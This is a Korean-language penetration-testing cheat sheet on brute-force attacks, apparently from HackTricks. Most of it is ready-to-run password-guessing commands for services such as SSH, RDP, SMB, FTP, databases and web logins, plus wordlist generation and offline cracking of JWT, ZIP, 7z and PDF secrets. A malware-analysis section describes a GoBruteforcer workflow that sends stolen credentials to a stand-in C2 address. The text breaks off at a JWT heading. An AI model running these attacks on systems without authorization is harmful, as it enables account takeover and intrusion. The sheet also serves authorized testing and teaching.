# <span class="translation-source-anchor" id="brute-force---cheatsheet"></span>무차별 대입 공격 - 치트 시트

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="default-credentials"></span>기본 자격 증명

사용 중인 기술의 기본 자격 증명을 **Google에서 검색**하거나, **다음 링크를 확인**하세요:

- [**https://github.com/ihebski/DefaultCreds-cheat-sheet**](https://github.com/ihebski/DefaultCreds-cheat-sheet)
- [**http://www.phenoelit.org/dpl/dpl.html**](http://www.phenoelit.org/dpl/dpl.html)
- [**http://www.vulnerabilityassessment.co.uk/passwordsC.htm**](http://www.vulnerabilityassessment.co.uk/passwordsC.htm)
- [**https://192-168-1-1ip.mobi/default-router-passwords-list/**](https://192-168-1-1ip.mobi/default-router-passwords-list/)
- [**https://datarecovery.com/rd/default-passwords/**](https://datarecovery.com/rd/default-passwords/)
- [**https://bizuns.com/default-passwords-list**](https://bizuns.com/default-passwords-list)
- [**https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv**](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Default-Credentials/default-passwords.csv)
- [**https://github.com/Dormidera/WordList-Compendium**](https://github.com/Dormidera/WordList-Compendium)
- [**https://www.cirt.net/passwords**](https://www.cirt.net/passwords)
- [**http://www.passwordsdatabase.com/**](http://www.passwordsdatabase.com)
- [**https://many-passwords.github.io/**](https://many-passwords.github.io)
- [**https://theinfocentric.com/**](https://theinfocentric.com/)

## <span class="translation-source-anchor" id="create-your-own-dictionaries"></span>**직접 사전 만들기**

대상에 관한 정보를 최대한 많이 수집하고 맞춤 사전을 생성하세요. 도움이 될 수 있는 도구:

### <span class="translation-source-anchor" id="crunch"></span>크런치

```bash
crunch 4 6 0123456789ABCDEF -o crunch1.txt #From length 4 to 6 using that alphabet
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha # Only length 4 using charset mixalpha (inside file charset.lst)

@ Lower case alpha characters
, Upper case alpha characters
% Numeric characters
^ Special characters including spac
crunch 6 8 -t ,@@^^%%
```

### <span class="translation-source-anchor" id="website-based-wordlists"></span>웹사이트 기반 단어 목록

```bash
# Cewl gets words from the victims page
cewl example.com -m 5 -w words.txt

# Tok (https://github.com/tomnomnom/hacks/tree/master/tok) gets words from a list of URLs
cat /path/to/urls.txt | tok

# https://github.com/m4ll0k/BBTz/blob/master/getjswords.py gets words from a list of JS URLs
cat /path/to/js-urls.txt | python3 getjswords.py
```

### [CUPP](https://github.com/Mebus/cupp)

피해자에 관해 알고 있는 정보(이름, 날짜 등)를 바탕으로 비밀번호 생성

```
python3 cupp.py -h
```

### <span class="translation-source-anchor" id="wister"></span>[위스터](https://github.com/cycurity/wister)

단어 집합을 입력하면 해당 단어의 다양한 변형을 만들 수 있는 단어 목록 생성 도구입니다. 특정 대상을 겨냥해 사용할 독창적이고 적합한 단어 목록을 만들 수 있습니다.

```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst

 __          _______  _____ _______ ______ _____
 \ \        / /_   _|/ ____|__   __|  ____|  __ \
  \ \  /\  / /  | | | (___    | |  | |__  | |__) |
   \ \/  \/ /   | |  \___ \   | |  |  __| |  _  /
    \  /\  /   _| |_ ____) |  | |  | |____| | \ \
     \/  \/   |_____|_____/   |_|  |______|_|  \_\

      Version 1.0.3                    Cycurity

Generating wordlist...
[########################################] 100%
Generated 67885 lines.

Finished in 0.920s.
```

### <span class="translation-source-anchor" id="pydictor"></span>[파이딕터](https://github.com/LandGrey/pydictor)

### <span class="translation-source-anchor" id="wordlists"></span>단어 목록

- [**https://github.com/danielmiessler/SecLists**](https://github.com/danielmiessler/SecLists)
- [**https://github.com/Dormidera/WordList-Compendium**](https://github.com/Dormidera/WordList-Compendium)
- [**https://github.com/kaonashi-passwords/Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi)
- [**https://github.com/google/fuzzing/tree/master/dictionaries**](https://github.com/google/fuzzing/tree/master/dictionaries)
- [**https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm**](https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm)
- [**https://weakpass.com/wordlist/**](https://weakpass.com/wordlist/)
- [**https://wordlists.assetnote.io/**](https://wordlists.assetnote.io/)
- [**https://github.com/fssecur3/fuzzlists**](https://github.com/fssecur3/fuzzlists)
- [**https://hashkiller.io/listmanager**](https://hashkiller.io/listmanager)
- [**https://github.com/Karanxa/Bug-Bounty-Wordlists**](https://github.com/Karanxa/Bug-Bounty-Wordlists)

## <span class="translation-source-anchor" id="internet-wide-bruteforcer-workflow-lessons-from-go-based-scanners"></span>인터넷 전역 무차별 대입 공격 워크플로(Go 기반 스캐너에서 얻은 교훈)

GoBruteforcer 악성코드의 스캔 워크플로에서 다음과 같은 동작이 관찰되었습니다. 정확한 값은 샘플마다 다릅니다.<sup>[[1]](#references)</sup>

- **아키텍처에 맞게 조정된 작업자 풀**을 유지합니다(예: `x86_64/arm64`에서는 동시 작업자 95개, `i686`에서는 85개, `armv5tel`에서는 35개, 그 외 아키텍처에서는 기본값 50개). 활성 작업자를 매초 확인하고 목표 수보다 적으면 작업자를 추가합니다. 각 작업자는 종료 전에 대상 IP를 최대 하나만 처리합니다.
- **임의의 공용 IPv4 주소**를 생성하되, 라우팅할 수 없음이 명백한 범위와 운영자가 제외한 일부 범위는 걸러냅니다. RFC1918, `100.64.0.0/10`, `127.0.0.0/8`, `0.0.0.0/8`, `169.254.0.0/16`, `198.18.0.0/15`, 멀티캐스트 `>=224.0.0.0/4`, 클라우드 비중이 높은 `/8` 대역(`3/15/16/56`)과 국방부(DoD) 관련 `/8` 대역(`6/7/11/21/22/26/28/29/30/33/55/214/215`).
- 서비스 포트를 **짧은 시간 제한(~2초)으로 확인**한 뒤 **평문 로그인** (FTP/21, MySQL/3306, Postgres/5432, HTTP/80을 통한 phpMyAdmin)을 시도합니다. C2에서 자격 증명을 가져오지 못하면 **작은 내장 자격 증명 목록**으로 대체합니다.
- 공통 브라우저 User-Agent를 재사용해 트래픽을 정상적인 것처럼 위장하면서, `http://<c2>:9090/pst?i=<ip>&c=<svc_code>&u=<user>&p=<pass>&e=<extra>`와 같은 작은 HTTP GET 비콘으로 **발견된 정보를 유출**합니다(서비스 코드 예: `1=PMA`, `2=MySQL`, `3=FTP`, `4=Postgres`).
- **phpMyAdmin 대입 공격**은 `GET /index.php?lang=en`으로 가능성이 높은 경로 약 80개를 무차별 대입하고, PMA 표식(`pmahomme` 테마/`phpmyadmin.css`/`navigation.php`)을 감지한 뒤 `codemirror.css?v=X.Y.Z`를 분석해 인증 방식을 구분할 수 있습니다: 버전 `<4.9`에서는 GET 매개변수 `pma_username`/`pma_password`를 허용하고, 버전 `>=4.9`에서는 `server=1`, CSRF `token` 및 동일한 자격 증명을 POST로 전송합니다.

## <span class="translation-source-anchor" id="brute-force-from-scan-files"></span>스캔 파일에서 무차별 대입

포트 스캔에서 찾은 모든 서비스를 테스트할 때 서비스마다 도구를 하나씩 실행하는 대신, [BruteSpray](https://github.com/x90skysn3k/brutespray)와 [bruter](https://github.com/vflame6/bruter)는 Nmap(GNMAP/XML), Nessus, 및 Nexpose 출력을 읽고 검색된 각 서비스에 맞는 모듈을 선택합니다.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
nmap -sV -oA scan 10.0.0.0/24 # writes scan.nmap, scan.gnmap and scan.xml

brutespray -f scan.gnmap -u admin -p passwords.txt

# Unauthenticated-access checks and vendor default credentials, then the built-in default wordlists
bruter all -n scan.xml --defaults --vulns
```

## <span class="translation-source-anchor" id="services"></span>서비스

서비스 이름을 기준으로 알파벳순 정렬.

### AFP

```bash
nmap -p 548 --script afp-brute <IP>
msf> use auxiliary/scanner/afp/afp_login
msf> set BLANK_PASSWORDS true
msf> set USER_AS_PASS true
msf> set PASS_FILE <PATH_PASSWDS>
msf> set USER_FILE <PATH_USERS>
msf> run
```

### AJP

```bash
nmap --script ajp-brute -p 8009 <IP>
```

### <span class="translation-source-anchor" id="amqp-activemq-rabbitmq-qpid-joram-and-solace"></span>AMQP (ActiveMQ, RabbitMQ, Qpid, JORAM 및 Solace)

```bash
legba amqp --target localhost:5672 --username admin --password data/passwords.txt [--amql-ssl]
```

### Cassandra

```bash
nmap --script cassandra-brute -p 9160 <IP>
# legba ScyllaDB / Apache Casandra
legba scylla --username cassandra --password wordlists/passwords.txt --target localhost:9042
```

### ClickHouse

[bruter](https://github.com/vflame6/bruter)

```bash
bruter clickhouse -t localhost:9000 -u default -p passwords.txt
```

### <span class="translation-source-anchor" id="cobalt-strike-team-server"></span>Cobalt Strike 팀 서버

운영자는 하나의 공유 비밀번호로 팀 서버에 연결하므로 추측할 사용자 이름은 없습니다. 시도되는 것은 비밀번호뿐입니다.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
bruter cobaltstrike -t <IP>:50050 -p passwords.txt
```

### CouchDB

```bash
msf> use auxiliary/scanner/couchdb/couchdb_login
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 5984 http-get /
```

### Docker Registry

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt  -P /usr/share/brutex/wordlists/password.lst 10.10.10.10 -s 5000 https-get /v2/
```

### Elasticsearch

```
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst localhost -s 9200 http-get /
```

### etcd

```bash
bruter etcd -t <IP>:2379 -u root -p passwords.txt
```

### FTP

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ftp
ncrack -p 21 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ftp
legba ftp --username admin --password wordlists/passwords.txt --target localhost:21
```

### <span class="translation-source-anchor" id="http-generic-brute"></span>HTTP 일반 무차별 대입

#### [**WFuzz**](../pentesting-web/web-tool-wfuzz.md)

### <span class="translation-source-anchor" id="http-basic-auth"></span>HTTP 기본 인증

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst sizzle.htb.local http-get /certsrv/
# Use https-get mode for https
medusa -h <IP> -u <username> -P  <passwords.txt> -M  http -m DIR:/path/to/auth -T 10
legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```

### HTTP - NTLM

```bash
legba http.ntlm1 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
legba http.ntlm2 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```

### <span class="translation-source-anchor" id="http---post-form"></span>HTTP - POST 양식

```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/password.lst domain.htb  http-post-form "/path/index.php:name=^USER^&password=^PASS^&enter=Sign+in:Login name or password is incorrect" -V
# Use https-post-form mode for https
```

http**s**의 경우 "http-post-form"을 "**https-post-form"** 으로 변경해야 합니다

### <span class="translation-source-anchor" id="http---cms----wordpress-joomla-or-drupal-or-moodle"></span>**HTTP - CMS --** (W)ordpress, (J)oomla, (D)rupal 또는 (M)oodle

```bash
cmsmap -f W/J/D/M -u a -p a https://wordpress.com
# Check also https://github.com/evilsocket/legba/wiki/HTTP
```

### IMAP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> imap -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 993 -f <IP> imap -V
nmap -sV --script imap-brute -p <PORT> <IP>
legba imap --username user --password data/passwords.txt --target localhost:993
```

### InfluxDB

인증되지 않은 액세스 및 토큰 기반 2.x API에 대해서는 [InfluxDB 침투 테스트(8086/TCP)](../network-services-pentesting/8086-pentesting-influxdb.md)를 참조하세요.

```bash
# InfluxDB 1.x HTTP API (Basic authentication)
bruter influxdb -t <IP>:8086 -u admin -p passwords.txt
```

### IRC

```bash
nmap -sV --script irc-brute,irc-sasl-brute --script-args userdb=/path/users.txt,passdb=/path/pass.txt -p <PORT> <IP>
```

### ISCSI

```bash
nmap -sV --script iscsi-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 3260 <IP>
```

### JWT

```bash
#hashcat
hashcat -m 16500 -a 0 jwt.txt .\wordlists\rockyou.txt

#John
john jwt.txt --wordlist=wordlists.txt --format=HMAC-SHA256

#https://github.com/ticarpi/jwt_tool
python3 jwt_tool.py -d wordlists.txt <JWT token>

#https://github.com/brendan-rius/c-jwt-cracker
./jwtcrack eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc 1234567890 8

#https://github.com/mazen160/jwt-pwn
python3 jwt-cracker.py -jwt eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc -w wordlist.txt

#https://github.com/lmammino/jwt-cracker
jwt-cracker "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.TJVA95OrM7E2cBab30RMHrHDcEfxjoYZgeFONFh7HgQ" "abcdefghijklmnopqrstuwxyz" 6
```

### LDAP

```bash
nmap --script ldap-brute -p 389 <IP>
legba ldap --target 127.0.0.1:389 --username admin --password @wordlists/passwords.txt --ldap-domain example.org --single-match
```

### MQTT

```
ncrack mqtt://127.0.0.1 --user test –P /root/Desktop/pass.txt -v
legba mqtt --target 127.0.0.1:1883 --username admin --password wordlists/passwords.txt
```

### Mongo

```bash
nmap -sV --script mongodb-brute -n -p 27017 <IP>
use auxiliary/scanner/mongodb/mongodb_login
legba mongodb --target localhost:27017 --username root --password data/passwords.txt
```

### MSSQL

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt
```

```bash
legba mssql --username SA --password wordlists/passwords.txt --target localhost:1433
```

### MySQL

```bash
# hydra
hydra -L usernames.txt -P pass.txt <IP> mysql

# msfconsole
msf> use auxiliary/scanner/mysql/mysql_login; set VERBOSE false

# medusa
medusa -h <IP/Host> -u <username> -P <password_list> <-f | to stop medusa on first success attempt> -t <threads> -M mysql

#Legba
legba mysql --username root --password wordlists/passwords.txt --target localhost:3306
```

### Neo4j

기본적으로 Neo4j는 로그인에 3회 실패하면 계정을 5초 동안 잠그며, 잠긴 계정은 올바른 비밀번호를 입력해도 로그인이 거부되므로, 속도 제한 없이 비밀번호를 추측하면 유효한 비밀번호를 놓칠 수 있습니다.<sup>[[21]](#references)</sup>

```bash
bruter neo4j -t <IP>:7687 -u neo4j -p passwords.txt
```

### OracleSQL

```bash
patator oracle_login sid=<SID> host=<IP> user=FILE0 password=FILE1 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017

./odat.py passwordguesser -s $SERVER -d $SID
./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt

#msf1
msf> use admin/oracle/oracle_login
msf> set RHOSTS <IP>
msf> set RPORT 1521
msf> set SID <SID>

#msf2, this option uses nmap and it fails sometimes for some reason
msf> use scanner/oracle/oracle_login
msf> set RHOSTS <IP>
msf> set RPORTS 1521
msf> set SID <SID>

#for some reason nmap fails sometimes when executing this script
nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid=<SID> <IP>

legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt
```

**oracle_login**을 **patator**와 함께 사용하려면 다음을 **설치**해야 합니다:

```bash
pip3 install cx_Oracle --upgrade
```

[오프라인 OracleSQL 해시 무차별 대입 공격](https://github.com/carlospolop/hacktricks/blob/master/network-services-pentesting/1521-1522-1529-pentesting-oracle-listener/remote-stealth-pass-brute-force.md#outer-perimeter-remote-stealth-pass-brute-force) (**버전 11.1.0.6, 11.1.0.7, 11.2.0.1, 11.2.0.2,** 및 **11.2.0.3**):

```bash
 nmap -p1521 --script oracle-brute-stealth --script-args oracle-brute-stealth.sid=DB11g -n 10.11.21.30
```

### POP

```bash
hydra -l USERNAME -P /path/to/passwords.txt -f <IP> pop3 -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 995 -f <IP> pop3 -V

# Insecure
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:110

# SSL
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:995 --pop3-ssl
```

### PostgreSQL

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> postgres
medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M postgres
ncrack –v –U /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP>:5432
patator pgsql_login host=<IP> user=FILE0 0=/root/Desktop/user.txt password=FILE1 1=/root/Desktop/pass.txt
use auxiliary/scanner/postgres/postgres_login
nmap -sV --script pgsql-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 5432 <IP>
legba pgsql --username admin --password wordlists/passwords.txt --target localhost:5432
```

### PPTP

설치할 `.deb` 패키지는 [https://http.kali.org/pool/main/t/thc-pptp-bruter/](https://http.kali.org/pool/main/t/thc-pptp-bruter/)에서 다운로드할 수 있습니다.

```bash
sudo dpkg -i thc-pptp-bruter*.deb #Install the package
cat rockyou.txt | thc-pptp-bruter –u <Username> <IP>
```

### RDP

```bash
ncrack -vv --user <User> -P pwds.txt rdp://<IP>
hydra -V -f -L <userslist> -P <passwlist> rdp://<IP>
legba rdp --target localhost:3389 --username admin --password data/passwords.txt [--rdp-domain <RDP_DOMAIN>] [--rdp-ntlm] [--rdp-admin-mode] [--rdp-auto-logon]
```

### Redis

```bash
msf> use auxiliary/scanner/redis/redis_login
nmap --script redis-brute -p 6379 <IP>
hydra –P /path/pass.txt redis://<IP>:<PORT> # 6379 is the default
legba redis --target localhost:6379 --username admin --password data/passwords.txt [--redis-ssl]
```

### Rexec

비밀번호 인증을 사용하는 Rexec 서비스 동작에 대해서는 [Rexec(512/TCP) 침투 테스트](../network-services-pentesting/512-pentesting-rexec.md)를 참조하세요.

```bash
hydra -l <username> -P <password_file> rexec://<Victim-IP> -v -V
```

### Rlogin

신뢰 호스트 인증 및 터미널 액세스에 대해서는 [Rlogin(513/TCP) 침투 테스트](../network-services-pentesting/pentesting-rlogin.md#rlogin-513tcp)를 참조하세요.

```bash
hydra -l <username> -P <password_file> rlogin://<Victim-IP> -v -V
```

### Rsh

신뢰 호스트 인증 및 원격 명령에 대해서는 [Rsh(514/TCP) 침투 테스트](../network-services-pentesting/pentesting-rlogin.md#rsh-514tcp)를 참조하세요.

```bash
hydra -L <Username_list> rsh://<Victim_IP> -v -V
```

[http://pentestmonkey.net/tools/misc/rsh-grind](http://pentestmonkey.net/tools/misc/rsh-grind)

### Rsync

```bash
nmap -sV --script rsync-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 873 <IP>
```

### RTSP

```bash
hydra -l root -P passwords.txt <IP> rtsp
```

### SFTP

```bash
legba sftp --username admin --password wordlists/passwords.txt --target localhost:22
# Try keys from a folder
legba sftp --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

### SNMP

```bash
msf> use auxiliary/scanner/snmp/snmp_login
nmap -sU --script snmp-brute <target> [--script-args snmp-brute.communitiesdb=<wordlist> ]
onesixtyone -c /usr/share/metasploit-framework/data/wordlists/snmp_default_pass.txt <IP>
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt target.com snmp
```

### SMB

```bash
nmap --script smb-brute -p 445 <IP>
hydra -l Administrator -P words.txt 192.168.1.12 smb -t 1
legba smb --target share.company.com --username admin --password data/passwords.txt [--smb-workgroup <SMB_WORKGROUP>] [--smb-share <SMB_SHARE>]
```

### SMPP

```bash
bruter smpp -t localhost:2775 -u smppclient1 -p passwords.txt
```

### SMTP

```bash
hydra -l <username> -P /path/to/passwords.txt <IP> smtp -V
hydra -l <username> -P /path/to/passwords.txt -s 587 <IP> -S -v -V #Port 587 for SMTP with SSL
legba smtp --username admin@example.com --password wordlists/passwords.txt --target localhost:25 [--smtp-mechanism <mech>]
```

### SOCKS

```bash
nmap  -vvv -sCV --script socks-brute --script-args userdb=users.txt,passdb=/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt,unpwndb.timelimit=30m -p 1080 <IP>
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt
# With alternative address
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt --socks5-address 'internal.company.com' --socks5-port 8080
```

### SQL Server

```bash
#Use the NetBIOS name of the machine as domain
crackmapexec mssql <IP> -d <Domain Name> -u usernames.txt -p passwords.txt
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt <IP> mssql
medusa -h <IP> –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M mssql
nmap -p 1433 --script ms-sql-brute --script-args mssql.domain=DOMAIN,userdb=customuser.txt,passdb=custompass.txt,ms-sql-brute.brute-windows-accounts <host> #Use domain if needed. Be careful with the number of passwords in the list, this could block accounts
msf> use auxiliary/scanner/mssql/mssql_login #Be careful, you can block accounts. If you have a domain set it and use USE_WINDOWS_ATHENT
```

### SSH

```bash
hydra -l root -P passwords.txt [-t 32] <IP> ssh
ncrack -p 22 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M ssh
patator ssh_login host=<ip> port=22 user=root 0=/path/passwords.txt password=FILE0 -x ignore:mesg='Authentication failed'
legba ssh --username admin --password wordlists/passwords.txt --target localhost:22
# Try keys from a folder
legba ssh --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```

#### <span class="translation-source-anchor" id="weak-ssh-keys--debian-predictable-prng"></span>취약한 SSH 키 / Debian 예측 가능 PRNG

일부 시스템에는 암호화 자료를 생성하는 데 사용되는 난수 시드에 알려진 결함이 있습니다. 이로 인해 키 공간이 크게 줄어들 수 있으며, [snowdroppe/ssh-keybrute](https://github.com/snowdroppe/ssh-keybrute)와 같은 도구로 무차별 대입 공격을 할 수 있습니다. [g0tmi1k/debian-ssh](https://github.com/g0tmi1k/debian-ssh)와 같이 미리 생성된 취약한 키 모음도 제공됩니다.

### <span class="translation-source-anchor" id="stomp-activemq-rabbitmq-hornetq-and-openmq"></span>STOMP (ActiveMQ, RabbitMQ, HornetQ 및 OpenMQ)

STOMP 텍스트 프로토콜은 RabbitMQ, ActiveMQ, HornetQ, OpenMQ와 같은 인기 메시지 큐 서비스와 **원활하게 통신하고 상호 작용할 수 있도록 하는** 널리 사용되는 메시징 프로토콜입니다. 표준화되고 효율적인 방식으로 메시지를 교환하고 다양한 메시징 작업을 수행할 수 있습니다.

```bash
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
```

### <span class="translation-source-anchor" id="telnet"></span>텔넷

```bash
hydra -l root -P passwords.txt [-t 32] <IP> telnet
ncrack -p 23 --user root -P passwords.txt <IP> [-T 5]
medusa -u root -P 500-worst-passwords.txt -h <IP> -M telnet

legba telnet \
    --username admin \
    --password wordlists/passwords.txt \
    --target localhost:23 \
    --telnet-user-prompt "login: " \
    --telnet-pass-prompt "Password: " \
    --telnet-prompt ":~$ " \
    --single-match # this option will stop the program when the first valid pair of credentials will be found, can be used with any plugin
```

### Vault (HashiCorp)

Vault의 사용자 잠금은 기본적으로 `userpass`, `ldap` 및 `approle` 인증 방법에 사용 설정되어 있습니다. 로그온에 5회 실패하면 사용자가 15분 동안 잠기며, 잠금이 해제될 때까지 로그인할 수 없습니다.<sup>[[22]](#references)</sup>

```bash
# userpass auth method at its default mount
bruter vault -t <IP>:8200 -u users.txt -p passwords.txt
```

### VNC

```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt -s <PORT> <IP> vnc
medusa -h <IP> –u root -P /root/Desktop/pass.txt –M vnc
ncrack -V --user root -P /root/Desktop/pass.txt <IP>:>POR>T
patator vnc_login host=<IP> password=FILE0 0=/root/Desktop/pass.txt –t 1 –x retry:fgep!='Authentication failure' --max-retries 0 –x quit:code=0
use auxiliary/scanner/vnc/vnc_login
nmap -p 5900,5901 --script vnc-brute --script-args brute.credfile=wordlist.txt <IP>
legba vnc --target localhost:5901 --password data/passwords.txt

#Metasploit
use auxiliary/scanner/vnc/vnc_login
set RHOSTS <ip>
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/passwords.lst
```

### WinRM

```bash
crackmapexec winrm <IP> -d <Domain Name> -u usernames.txt -p passwords.txt
```


## <span class="translation-source-anchor" id="local"></span>로컬

### <span class="translation-source-anchor" id="online-cracking-databases"></span>온라인 크래킹 데이터베이스

- [~~http://hashtoolkit.com/reverse-hash?~~](http://hashtoolkit.com/reverse-hash?) (MD5 및 SHA1)
- [https://shuck.sh/get-shucking.php](https://shuck.sh/get-shucking.php) (MSCHAPv2/PPTP-VPN/NetNTLMv1, ESS/SSP 사용 여부 및 모든 챌린지 값 지원)
- [https://www.onlinehashcrack.com/](https://www.onlinehashcrack.com) (해시, WPA2 캡처 및 MSOffice, ZIP, PDF 등의 아카이브)
- [https://crackstation.net/](https://crackstation.net) (해시)
- [https://md5decrypt.net/](https://md5decrypt.net) (MD5)
- [https://gpuhash.me/](https://gpuhash.me) (해시 및 파일 해시)
- [https://hashes.org/search.php](https://hashes.org/search.php) (해시)
- [https://www.cmd5.org/](https://www.cmd5.org) (해시)
- [https://hashkiller.co.uk/Cracker](https://hashkiller.co.uk/Cracker) (MD5, NTLM, SHA1, MySQL5, SHA256, SHA512)
- [https://www.md5online.org/md5-decrypt.html](https://www.md5online.org/md5-decrypt.html) (MD5)
- [http://reverse-hash-lookup.online-domain-tools.com/](http://reverse-hash-lookup.online-domain-tools.com)

해시를 무차별 대입 공격으로 풀기 전에 확인해 보세요.

### ZIP

```bash
#sudo apt-get install fcrackzip
fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' chall.zip
```

```bash
zip2john file.zip > zip.john
john zip.john
```

```bash
#$zip2$*0*3*0*a56cb83812be3981ce2a83c581e4bc4f*4d7b*24*9af41ff662c29dfff13229eefad9a9043df07f2550b9ad7dfc7601f1a9e789b5ca402468*694b6ebb6067308bedcd*$/zip2$
hashcat.exe -m 13600 -a 0 .\hashzip.txt .\wordlists\rockyou.txt
.\hashcat.exe -m 13600 -i -a 0 .\hashzip.txt #Incremental attack
```

#### <span class="translation-source-anchor" id="known-plaintext-zip-attack"></span>알려진 평문 ZIP 공격

암호화 전 스트림의 최소 12바이트(연속된 8바이트 포함)를 알고 있다면 **ZipCrypto** 항목에 [`bkcrack`](https://github.com/kimci86/bkcrack)을 사용하세요. 저장된 항목에서는 원본 파일 바이트가 해당 스트림으로 노출됩니다. DEFLATE 항목의 경우 원본 파일만 아는 것으로는 충분하지 않습니다. 공격에는 압축기와 설정에 따라 달라지는 일치하는 압축 바이트가 필요합니다. `bkcrack`은 내부 키를 복구합니다. 원래 비밀번호 복구는 선택 사항입니다.<sup>[[16]](#references)[[17]](#references)</sup> 구조 분석을 위한 ZIP 분류는 [ZIP 트릭](../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/zips-tricks.md)을 참조하세요.

```bash
bkcrack -L encrypted.zip  # identify ZipCrypto and Store/Deflate entries
# Stored member: known.txt contains the member's original bytes (or a known prefix).
bkcrack -C encrypted.zip -c entry.txt -p known.txt
# Deflated member: matching.zip must contain the same compressed stream.
bkcrack -C encrypted.zip -c entry.txt -P matching.zip -p entry.txt
# Replace KEY0..KEY2 with the three recovered keys; assumes entries share a password.
bkcrack -C encrypted.zip -k KEY0 KEY1 KEY2 -D decrypted.zip
```

### 7z

```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
```

```bash
#Download and install requirements for 7z2john
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```

### PDF

```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
#pdf2john didn't work well, john didn't know which hash type was
# To permanently decrypt the pdf
sudo apt-get install qpdf
qpdf --password=<PASSWORD> --decrypt encrypted.pdf plaintext.pdf
```

### <span class="translation-source-anchor" id="pdf-owner-password"></span>PDF 소유자 비밀번호

PDF 소유자 비밀번호를 해독하려면 다음을 확인하세요: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
